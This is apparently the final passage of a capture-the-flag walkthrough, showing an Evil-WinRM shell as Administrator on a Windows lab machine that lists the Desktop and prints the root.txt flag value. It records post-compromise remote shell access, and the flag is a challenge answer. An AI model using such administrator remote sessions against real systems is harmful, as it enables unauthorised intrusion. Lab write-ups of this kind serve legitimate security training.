*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ..\des*
*Evil-WinRM* PS C:\Users\Administrator\Desktop> ls

    Directory: C:\Users\Administrator\Desktop

Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---        5/27/2025   6:02 PM             34 root.txt

*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
8a14d7110b514fbfc5558479e9227dd0
```
